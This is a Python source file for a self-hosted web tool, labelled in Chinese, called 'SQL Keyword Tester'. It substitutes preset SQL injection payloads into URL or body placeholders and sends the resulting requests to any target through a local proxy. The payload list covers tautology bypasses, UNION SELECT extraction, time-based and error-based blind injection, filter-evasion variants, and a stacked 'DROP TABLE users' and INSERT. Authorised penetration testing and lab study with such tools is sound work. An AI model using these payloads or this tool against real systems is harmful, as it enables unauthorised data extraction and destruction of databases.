"""
SQL Keyword Testing Tool —— URL 模板 + 占位符替换，Web 界面
用法: python main.py  然后浏览器打开 http://localhost:8888

URL 模板中使用 {参数名} 作为占位符，例如:
    http://localhost/index.php?query={test}
    http://localhost/api?id={user}&pass={pwd}
    http://localhost/search?q={keyword}&page=1
"""

import json
import urllib.request
import urllib.parse
import urllib.error
import re
from http.server import HTTPServer, BaseHTTPRequestHandler

# ── 预置 SQL 注入 payload ──────────────────────────────────────────

SQL_PAYLOADS = [
    {"label": "单引号",        "value": "'"},
    {"label": "双引号",        "value": '"'},
    {"label": "反斜杠",        "value": "\\"},
    {"label": "OR 1=1",       "value": "' OR '1'='1"},
    {"label": "OR 1=1 --",    "value": "' OR 1=1 --"},
    {"label": "OR 1=1 #",     "value": "' OR 1=1 #"},
    {"label": "AND 1=1",      "value": "' AND '1'='1"},
    {"label": "AND 1=2",      "value": "' AND '1'='2"},
    {"label": "UNION SELECT NULL",     "value": "' UNION SELECT NULL--"},
    {"label": "UNION SELECT 1,2,3",    "value": "' UNION SELECT 1,2,3--"},
    {"label": "UNION SELECT @@version","value": "' UNION SELECT @@version--"},
    {"label": "SLEEP(5) MySQL",        "value": "' AND SLEEP(5)--"},
    {"label": "pg_sleep(5) PG",        "value": "' AND pg_sleep(5)--"},
    {"label": "WAITFOR DELAY MSSQL",   "value": "'; WAITFOR DELAY '00:00:05'--"},
    {"label": "extractvalue",          "value": "' AND extractvalue(1,concat(0x7e,database()))--"},
    {"label": "updatexml",             "value": "' AND updatexml(1,concat(0x7e,database()),1)--"},
    {"label": "Stacked DROP",          "value": "'; DROP TABLE users--"},
    {"label": "Stacked INSERT",        "value": "'; INSERT INTO users VALUES('hack','pass')--"},
    {"label": "-- 注释",       "value": "'--"},
    {"label": "# 注释",        "value": "'#"},
    {"label": "/* 注释 */",    "value": "'/**/OR/**/1=1"},
    {"label": "大小写绕过",    "value": "' oR 1=1--"},
    {"label": "双写绕过",      "value": "' UNUNIONION SELECT 1--"},
    {"label": "URL编码",       "value": "%27%20OR%201=1--"},
    {"label": "NULL字节 %00",  "value": "%00' OR 1=1--"},
    {"label": "宽字节 %df",    "value": "%df' OR 1=1--"},
]

PAYLOADS_JSON = json.dumps(SQL_PAYLOADS, ensure_ascii=False)

# ── HTML 页面 ────────────────────────────────────────────────────────

HTML_PAGE = r"""<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>SQL Keyword Tester</title>
<style>
  :root {
    --bg: #0d1117; --surface: #161b22; --border: #30363d;
    --text: #c9d1d9; --dim: #8b949e; --accent: #58a6ff;
    --danger: #f85149; --success: #3fb950; --warn: #d2991d;
  }
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body {
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Helvetica, Arial, sans-serif;
    background: var(--bg); color: var(--text); min-height: 100vh;
  }
  .container { max-width: 1000px; margin: 0 auto; padding: 24px 16px; }
  h1 { font-size: 22px; margin-bottom: 4px; }
  .subtitle { color: var(--dim); font-size: 13px; margin-bottom: 20px; }
  .hint { color: var(--dim); font-size: 12px; margin-top: 4px; }
  .hint code { color: var(--accent); background: var(--bg); padding: 1px 5px; border-radius: 3px; }

  .card { background: var(--surface); border: 1px solid var(--border);
          border-radius: 8px; padding: 18px; margin-bottom: 14px; }
  .card-title { font-size: 14px; font-weight: 600; margin-bottom: 12px; }

  .row { display: flex; gap: 10px; align-items: flex-end; flex-wrap: wrap; }
  .field { display: flex; flex-direction: column; gap: 4px; }
  .field label { font-size: 12px; color: var(--dim); font-weight: 500; }
  .field input, .field select, .field textarea {
    background: var(--bg); border: 1px solid var(--border); border-radius: 6px;
    color: var(--text); padding: 8px 10px; font-size: 13px; outline: none;
    font-family: "SF Mono", "Fira Code", "Consolas", monospace;
    transition: border-color .15s;
  }
  .field input:focus, .field select:focus, .field textarea:focus { border-color: var(--accent); }
  .field select { width: 110px; }
  .field textarea { width: 100%; min-height: 70px; resize: vertical; }

  .btn {
    background: var(--accent); color: #fff; border: none; border-radius: 6px;
    padding: 8px 18px; font-size: 13px; font-weight: 600; cursor: pointer;
    white-space: nowrap;
  }
  .btn:hover { opacity: 0.85; }
  .btn:disabled { opacity: 0.5; cursor: not-allowed; }
  .btn-sm { padding: 4px 10px; font-size: 12px; }
  .btn-outline { background: transparent; border: 1px solid var(--border); color: var(--text); }

  /* ── 占位符槽位 ── */
  .slots { display: flex; flex-direction: column; gap: 6px; }
  .slot-row {
    display: flex; align-items: center; gap: 10px;
    background: var(--bg); border: 1px solid var(--border);
    border-radius: 6px; padding: 6px 10px;
  }
  .slot-label {
    font-weight: 700; color: var(--accent); font-size: 13px;
    font-family: "SF Mono", "Fira Code", "Consolas", monospace;
    min-width: 80px;
  }
  .slot-input { flex: 1; }
  .slot-input input {
    width: 100%; background: transparent; border: none; color: var(--text);
    font-size: 13px; font-family: "SF Mono", "Fira Code", "Consolas", monospace;
    outline: none;
  }
  .slot-btn { flex-shrink: 0; }
  .no-slots { color: var(--dim); font-size: 13px; padding: 6px 0; }

  /* ── payload 芯片 ── */
  .payload-grid { display: flex; flex-wrap: wrap; gap: 5px; margin-top: 6px; }
  .payload-chip {
    background: var(--bg); border: 1px solid var(--border); border-radius: 100px;
    padding: 3px 10px; font-size: 12px; cursor: pointer; white-space: nowrap;
    font-family: "SF Mono", "Fira Code", "Consolas", monospace;
    transition: all .15s;
  }
  .payload-chip:hover { border-color: var(--accent); color: var(--accent); }
  .payload-chip.active { border-color: var(--accent); background: rgba(88,166,255,0.12); color: var(--accent); }

  /* ── 响应 ── */
  .response-area { margin-top: 12px; border: 1px solid var(--border); border-radius: 6px; overflow: hidden; }
  .response-bar {
    display: flex; align-items: center; justify-content: space-between;
    background: var(--bg); padding: 6px 12px; font-size: 12px;
    border-bottom: 1px solid var(--border); flex-wrap: wrap; gap: 8px;
  }
  .status { font-weight: 600; }
  .status.ok { color: var(--success); }
  .status.err { color: var(--danger); }
  .status.warn { color: var(--warn); }
  pre#responseBody {
    background: var(--bg); padding: 14px; font-size: 12px; line-height: 1.5;
    overflow-x: auto; max-height: 420px; white-space: pre-wrap; word-break: break-all;
    font-family: "SF Mono", "Fira Code", "Consolas", monospace;
  }

  /* ── 历史 ── */
  .history-item {
    font-size: 12px; padding: 6px 10px; border-bottom: 1px solid var(--border);
    cursor: pointer; display: flex; gap: 8px; align-items: center;
  }
  .history-item:hover { background: var(--bg); }
  .history-method { font-weight: 700; color: var(--accent); min-width: 40px; }
  .history-url { overflow: hidden; text-overflow: ellipsis; white-space: nowrap; flex: 1; }
</style>
</head>
<body>
<div class="container">
  <h1>&#128737; SQL Keyword Tester</h1>
  <p class="subtitle">
    在 URL 中用 <code>{参数名}</code> 标记测试点，
    例如 <code>http://localhost/index.php?query={test}</code>
  </p>

  <!-- 1. 请求配置 -->
  <div class="card">
    <div class="card-title">&#128279; 请求</div>
    <div class="row">
      <div class="field">
        <label>方法</label>
        <select id="method">
          <option>GET</option><option>POST</option><option>PUT</option>
          <option>DELETE</option><option>PATCH</option>
        </select>
      </div>
      <div class="field" style="flex:1; min-width: 360px;">
        <label>URL 模板（用 {name} 标记测试参数）</label>
        <input id="url" type="text"
          placeholder="http://localhost/index.php?query={test}">
      </div>
      <button class="btn" id="sendBtn" onclick="sendRequest()">&#9654; 发送</button>
    </div>
  </div>

  <!-- 2. 占位符 -> 自动识别 -->
  <div class="card" id="slotsCard" style="display:none;">
    <div class="card-title">&#128278; 测试参数（占位符）</div>
    <div class="slots" id="slotsContainer"></div>
    <div class="no-slots" id="noSlots">
      在 URL 或 Body 中写入 <code>{name}</code> 后自动识别
    </div>
  </div>

  <!-- 3. Payload 预设 -->
  <div class="card">
    <div class="card-title">&#128137; Payload 预设
      <span style="font-weight:400;font-size:11px;color:var(--dim);">
        —— 点击填入 <span id="activeSlotName" style="color:var(--accent);">(选中占位符)</span>
      </span>
    </div>
    <div class="payload-grid" id="payloadGrid"></div>
  </div>

  <!-- 4. Body（POST/PUT/PATCH） -->
  <div class="card" id="bodyCard" style="display:none;">
    <div class="card-title">&#128221; 请求体 (Body) —— 也支持 {参数名}</div>
    <div class="field">
      <textarea id="bodyText" placeholder='{"user":"{user}","pass":"{pass}"}'></textarea>
    </div>
  </div>

  <!-- 5. 自定义 Header -->
  <div class="card">
    <div class="card-title">&#128295; 自定义请求头</div>
    <div id="headersContainer">
      <div class="row" style="margin-bottom:6px;">
        <input type="text" placeholder="Header 名" class="header-key" style="width:180px;">
        <input type="text" placeholder="Header 值" class="header-val" style="width:220px;">
        <button class="btn btn-sm btn-outline" onclick="this.parentElement.remove()">&times;</button>
      </div>
    </div>
    <button class="btn btn-sm btn-outline" style="margin-top:6px;"
            onclick="addHeaderRow()">&#10133; 添加 Header</button>
  </div>

  <!-- 6. 响应 -->
  <div class="card" id="responseCard" style="display:none;">
    <div class="card-title">&#128229; 响应</div>
    <div class="response-area">
      <div class="response-bar">
        <span>Status: <span class="status" id="respStatus">-</span></span>
        <span style="color:var(--dim);">耗时: <span id="respTime">-</span></span>
        <span style="color:var(--dim);">大小: <span id="respSize">-</span></span>
      </div>
      <pre id="responseBody"></pre>
    </div>
  </div>

  <!-- 7. 历史 -->
  <div class="card">
    <div class="card-title" style="justify-content:space-between;display:flex;">
      &#128337; 历史
      <button class="btn btn-sm btn-outline" onclick="clearHistory()">清空</button>
    </div>
    <div id="historyList"><div style="padding:10px;color:var(--dim);font-size:12px;">暂无记录</div></div>
  </div>
</div>

<script>
var PAYLOADS = PAYLOADS_PLACEHOLDER;
var activeSlot = null;   // 当前选中要填充的占位符名
var history = [];

// ══════ 初始化 ══════
document.addEventListener('DOMContentLoaded', function() {
  renderPayloads();
  document.getElementById('method').addEventListener('change', toggleBody);
  document.getElementById('url').addEventListener('input', parseSlots);
  document.getElementById('bodyText').addEventListener('input', parseSlots);
  toggleBody();
  loadHistory();
  parseSlots();
});

// ══════ Payload 网格 ══════
function renderPayloads() {
  var grid = document.getElementById('payloadGrid');
  PAYLOADS.forEach(function(p) {
    var chip = document.createElement('span');
    chip.className = 'payload-chip';
    chip.textContent = p.label;
    chip.title = p.value;
    chip.onclick = function() { fillActiveSlot(p.value); };
    grid.appendChild(chip);
  });
}

function fillActiveSlot(val) {
  if (!activeSlot) {
    // 没选中槽位 -> 找第一个空槽位自动填
    var first = document.querySelector('.slot-input input');
    if (first) { first.value = val; parseSlots(); return; }
    alert('请先在 URL 中写入 {参数名} 占位符');
    return;
  }
  var input = document.getElementById('slot_' + activeSlot);
  if (input) { input.value = val; highlightPayload(activeSlot); }
}

// ══════ 占位符解析 ══════
function parseSlots() {
  var url = document.getElementById('url').value;
  var body = document.getElementById('bodyText').value;
  var text = url + '\n' + body;
  var names = [];
  var re = /\{(\w+)\}/g;
  var m;
  while ((m = re.exec(text)) !== null) {
    if (names.indexOf(m[1]) < 0) names.push(m[1]);
  }

  var card = document.getElementById('slotsCard');
  var container = document.getElementById('slotsContainer');
  var noSlots = document.getElementById('noSlots');

  if (names.length === 0) {
    card.style.display = 'none';
    return;
  }
  card.style.display = '';

  // 保留已有值
  var oldValues = {};
  container.querySelectorAll('.slot-input input').forEach(function(inp) {
    var n = inp.dataset.name;
    if (n) oldValues[n] = inp.value;
  });

  container.innerHTML = '';
  names.forEach(function(name) {
    var div = document.createElement('div');
    div.className = 'slot-row';
    div.id = 'slotRow_' + name;
    div.onclick = function(e) { selectSlot(name); };
    div.innerHTML =
      '<span class="slot-label">{' + name + '}</span>'
      + '<span class="slot-input"><input id="slot_' + name + '" data-name="' + name + '" '
      + '  placeholder="输入测试值..." value="' + (oldValues[name] || '') + '"></span>'
      + '<button class="btn btn-sm btn-outline slot-btn" '
      + '  onclick="event.stopPropagation();clearSlot(\'' + name + '\')">清空</button>';
    container.appendChild(div);
  });

  // 如果当前 activeSlot 不在列表中则清除
  if (activeSlot && names.indexOf(activeSlot) < 0) {
    activeSlot = null;
    updateActiveLabel();
  }
  // 默认选中第一个
  if (!activeSlot && names.length > 0) {
    selectSlot(names[0]);
  }
}

function selectSlot(name) {
  activeSlot = name;
  // 高亮
  document.querySelectorAll('.slot-row').forEach(function(r) {
    r.style.borderColor = 'var(--border)';
  });
  var row = document.getElementById('slotRow_' + name);
  if (row) row.style.borderColor = 'var(--accent)';
  updateActiveLabel();
}

function updateActiveLabel() {
  document.getElementById('activeSlotName').textContent =
    activeSlot ? '{' + activeSlot + '}' : '(未选中)';
}

function clearSlot(name) {
  var inp = document.getElementById('slot_' + name);
  if (inp) { inp.value = ''; inp.focus(); }
}

// ══════ Body 切换 ══════
function toggleBody() {
  var m = document.getElementById('method').value;
  var show = ['POST','PUT','PATCH'].indexOf(m) >= 0;
  document.getElementById('bodyCard').style.display = show ? '' : 'none';
  if (!show) document.getElementById('bodyText').value = '';
  parseSlots();
}

// ══════ Header ══════
function addHeaderRow() {
  var div = document.createElement('div');
  div.className = 'row';
  div.style.marginBottom = '6px';
  div.innerHTML =
    '<input type="text" placeholder="Header 名" class="header-key" style="width:180px;">'
    + '<input type="text" placeholder="Header 值" class="header-val" style="width:220px;">'
    + '<button class="btn btn-sm btn-outline" onclick="this.parentElement.remove()">&times;</button>';
  document.getElementById('headersContainer').appendChild(div);
}

function collectHeaders() {
  var h = {};
  document.querySelectorAll('#headersContainer .row').forEach(function(row) {
    var k = row.querySelector('.header-key');
    var v = row.querySelector('.header-val');
    if (k && v && k.value.trim()) h[k.value.trim()] = v.value;
  });
  return h;
}

// ══════ 收集占位符值 ══════
function collectSlotValues() {
  var vals = {};
  document.querySelectorAll('.slot-input input').forEach(function(inp) {
    var n = inp.dataset.name;
    if (n) vals[n] = inp.value;
  });
  return vals;
}

// ══════ 替换占位符 ══════
function fillTemplate(tmpl, values, encode) {
  return tmpl.replace(/\{(\w+)\}/g, function(_, name) {
    var v = values[name] !== undefined ? values[name] : '{' + name + '}';
    return encode ? encodeURIComponent(v) : v;
  });
}

// ══════ 发送请求 ══════
async function sendRequest() {
  var method = document.getElementById('method').value;
  var urlTmpl = document.getElementById('url').value.trim();
  var bodyTmpl = document.getElementById('bodyText').value;
  var headers = collectHeaders();
  var slotVals = collectSlotValues();

  // URL 中占位符替换后 encodeURIComponent；Body 保持原样
  var url = fillTemplate(urlTmpl, slotVals, true);
  var body = fillTemplate(bodyTmpl, slotVals, false);

  if (!url) { alert('请输入目标 URL'); return; }

  var btn = document.getElementById('sendBtn');
  btn.disabled = true;
  btn.textContent = '发送中...';

  var payload = { method: method, url: url, headers: headers, body: body };

  // 显示实际请求预览
  document.getElementById('responseCard').style.display = '';
  document.getElementById('respStatus').textContent = '...';
  document.getElementById('respStatus').className = 'status';
  document.getElementById('respTime').textContent = '-';
  document.getElementById('respSize').textContent = '-';
  document.getElementById('responseBody').textContent =
    method + ' ' + url + '\n\n' + (body || '(no body)');

  try {
    var resp = await fetch('/api/test', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    var data = await resp.json();
    showResponse(data);
    addHistory({ method: method, url: url, body: body,
                 status: data.status, time: data.elapsed_ms });
  } catch (e) {
    showResponse({ status: -1, headers: {}, body: 'Request failed: ' + e.message, elapsed_ms: 0 });
  }
  btn.disabled = false;
  btn.textContent = '\u25b6 发送';
}

function showResponse(data) {
  document.getElementById('responseCard').style.display = '';
  var st = document.getElementById('respStatus');
  st.textContent = data.status || 'Error';
  st.className = 'status ' + (data.status < 300 ? 'ok' : data.status < 500 ? 'warn' : 'err');
  document.getElementById('respTime').textContent = (data.elapsed_ms || 0) + 'ms';
  document.getElementById('respSize').textContent = formatSize((data.body || '').length);

  var out = '';
  if (data.headers) {
    Object.keys(data.headers).forEach(function(k) {
      out += k + ': ' + data.headers[k] + '\n';
    });
    out += '\n';
  }
  out += data.body || '';
  document.getElementById('responseBody').textContent = out;
  document.getElementById('responseCard').scrollIntoView({ behavior: 'smooth' });
}

function formatSize(bytes) {
  if (bytes < 1024) return bytes + ' B';
  if (bytes < 1048576) return (bytes / 1024).toFixed(1) + ' KB';
  return (bytes / 1048576).toFixed(1) + ' MB';
}

// ══════ 历史 ══════
function addHistory(entry) {
  entry.id = Date.now();
  history.unshift(entry);
  if (history.length > 50) history.length = 50;
  saveHistory();
  renderHistory();
}

function renderHistory() {
  var list = document.getElementById('historyList');
  if (!history.length) {
    list.innerHTML = '<div style="padding:10px;color:var(--dim);font-size:12px;">暂无记录</div>';
    return;
  }
  list.innerHTML = history.map(function(h) {
    var color = h.status < 300 ? 'var(--success)' : h.status < 500 ? 'var(--warn)' : 'var(--danger)';
    return '<div class="history-item" onclick="replayHistory(' + h.id + ')">'
      + '<span class="history-method">' + h.method + '</span>'
      + '<span class="history-url" title="' + h.url + '">' + h.url + '</span>'
      + '<span style="color:' + color + ';">' + h.status + '</span>'
      + '<span style="color:var(--dim);margin-left:auto;">' + h.time + 'ms</span>'
      + '</div>';
  }).join('');
}

function replayHistory(id) {
  var h = history.find(function(e) { return e.id === id; });
  if (!h) return;
  document.getElementById('method').value = h.method;
  document.getElementById('url').value = h.url;
  document.getElementById('bodyText').value = h.body || '';
  toggleBody();
  parseSlots();
  window.scrollTo({ top: 0, behavior: 'smooth' });
}

function clearHistory() { history = []; saveHistory(); renderHistory(); }

function saveHistory() {
  try { localStorage.setItem('sql_tester_history', JSON.stringify(history)); } catch(_) {}
}
function loadHistory() {
  try {
    var raw = localStorage.getItem('sql_tester_history');
    if (raw) { history = JSON.parse(raw); renderHistory(); }
  } catch(_) {}
}
</script>
</body>
</html>
""".replace("PAYLOADS_PLACEHOLDER", PAYLOADS_JSON)


# ── HTTP 服务 ────────────────────────────────────────────────────────

class Handler(BaseHTTPRequestHandler):

    def log_message(self, fmt, *args):
        print(f"[{self.client_address[0]}] {args[0]}")

    def _send_json(self, data, code=200):
        body = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", len(body))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path == "/":
            self._serve_html()
        else:
            self.send_error(404)

    def do_POST(self):
        if self.path == "/api/test":
            self._handle_test()
        else:
            self.send_error(404)

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.end_headers()

    def _serve_html(self):
        body = HTML_PAGE.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", len(body))
        self.end_headers()
        self.wfile.write(body)

    def _handle_test(self):
        import time
        start = time.time()

        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length)
        try:
            req = json.loads(raw)
        except json.JSONDecodeError:
            self._send_json({"error": "Invalid JSON"}, 400)
            return

        method = (req.get("method") or "GET").upper()
        url = req.get("url", "")
        headers = req.get("headers", {})
        body_text = req.get("body", "")

        if not url:
            self._send_json({"error": "URL is required"}, 400)
            return

        body_bytes = body_text.encode("utf-8") if body_text else None

        # 编码 URL 中的特殊字符（空格等）
        parsed = urllib.parse.urlparse(url)
        safe_path = urllib.parse.quote(urllib.parse.unquote(parsed.path), safe="/:@!$&'()*+,;=")
        safe_query = urllib.parse.quote(urllib.parse.unquote(parsed.query), safe="/:@!$&'()*+,;=")
        url = urllib.parse.urlunparse((
            parsed.scheme, parsed.netloc, safe_path,
            parsed.params, safe_query, parsed.fragment
        ))

        req_obj = urllib.request.Request(url, data=body_bytes, method=method)

        for k, v in headers.items():
            req_obj.add_header(k, v)
        if body_bytes and "Content-Length" not in headers:
            req_obj.add_header("Content-Length", str(len(body_bytes)))

        resp_headers = {}
        resp_body = ""
        status = -1

        try:
            with urllib.request.urlopen(req_obj, timeout=15) as resp:
                status = resp.status
                resp_headers = dict(resp.headers)
                resp_body = resp.read().decode("utf-8", errors="replace")
        except urllib.error.HTTPError as e:
            status = e.code
            resp_headers = dict(e.headers)
            try:
                resp_body = e.read().decode("utf-8", errors="replace")
            except Exception:
                resp_body = str(e)
        except Exception as e:
            resp_body = f"连接错误: {e}"
            status = -1

        elapsed = round((time.time() - start) * 1000)
        self._send_json({
            "status": status,
            "headers": resp_headers,
            "body": resp_body,
            "elapsed_ms": elapsed,
        })


def main():
    port = 8888
    server = HTTPServer(("0.0.0.0", port), Handler)
    print(f"\n  SQL Keyword Tester -> http://localhost:{port}\n")
    print("  URL 模板示例: http://localhost/index.php?query={test}\n")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n  已关闭")
        server.server_close()


if __name__ == "__main__":
    main()
